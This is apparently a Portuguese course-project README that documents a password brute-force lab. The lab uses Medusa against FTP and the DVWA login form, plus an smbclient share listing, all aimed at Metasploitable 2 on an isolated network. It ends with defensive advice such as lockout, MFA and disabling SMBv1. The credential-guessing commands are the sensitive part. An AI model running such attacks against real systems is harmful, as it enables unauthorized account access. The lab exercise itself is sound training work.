# projeto-medusa
Projeto do curso de cybersegurança  Zero a prática
Para esse projeto o laboratório foi montado em VirtualBox usando rede isolada Host-Only entre Kali Linux e Metasploitable 2.

Comandos utilizados:

FTP
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp
![Resultado FTP](images/ftp1.jpeg)
![Resultado FTP](images/ftp2.jpeg)

DVWA
medusa -h 192.168.56.101 -u admin -P senhas.txt -M http -m DIR:/dvwa/vulnerabilities/brute/ -m FORM:username,password -m DENY-SIGNAL:"Username and/or password incorrect" -m COOKIE:"PHPSESSID=SEU_COOKIE_AQUI; security=low"
![Resultado FTP](images/DVWA.png)

SMB
smbclient -L //192.168.56.102 -U msfadmin --option="client min protocol=NT1"
![Resultado FTP](images/SMB.png)

Dicas e exemplos de como se defender de ataques:

Política de senhas fortes e MFA: Exigir senhas longas, complexas e autenticação de dois fatores.

Bloqueio de conta (Account Lockout) e Rate Limiting: Bloquear temporariamente o IP ou usuário após 3 a 5 tentativas erradas (ferramentas como Fail2Ban no Linux).

Desativar protocolos inseguros: Substituir FTP por SFTP (criptografado) e desabilitar versões antigas do SMB (como SMBv1).

CAPTCHA em formulários Web: Impede que scripts automatizados enviem requisições em massa na tela de login.
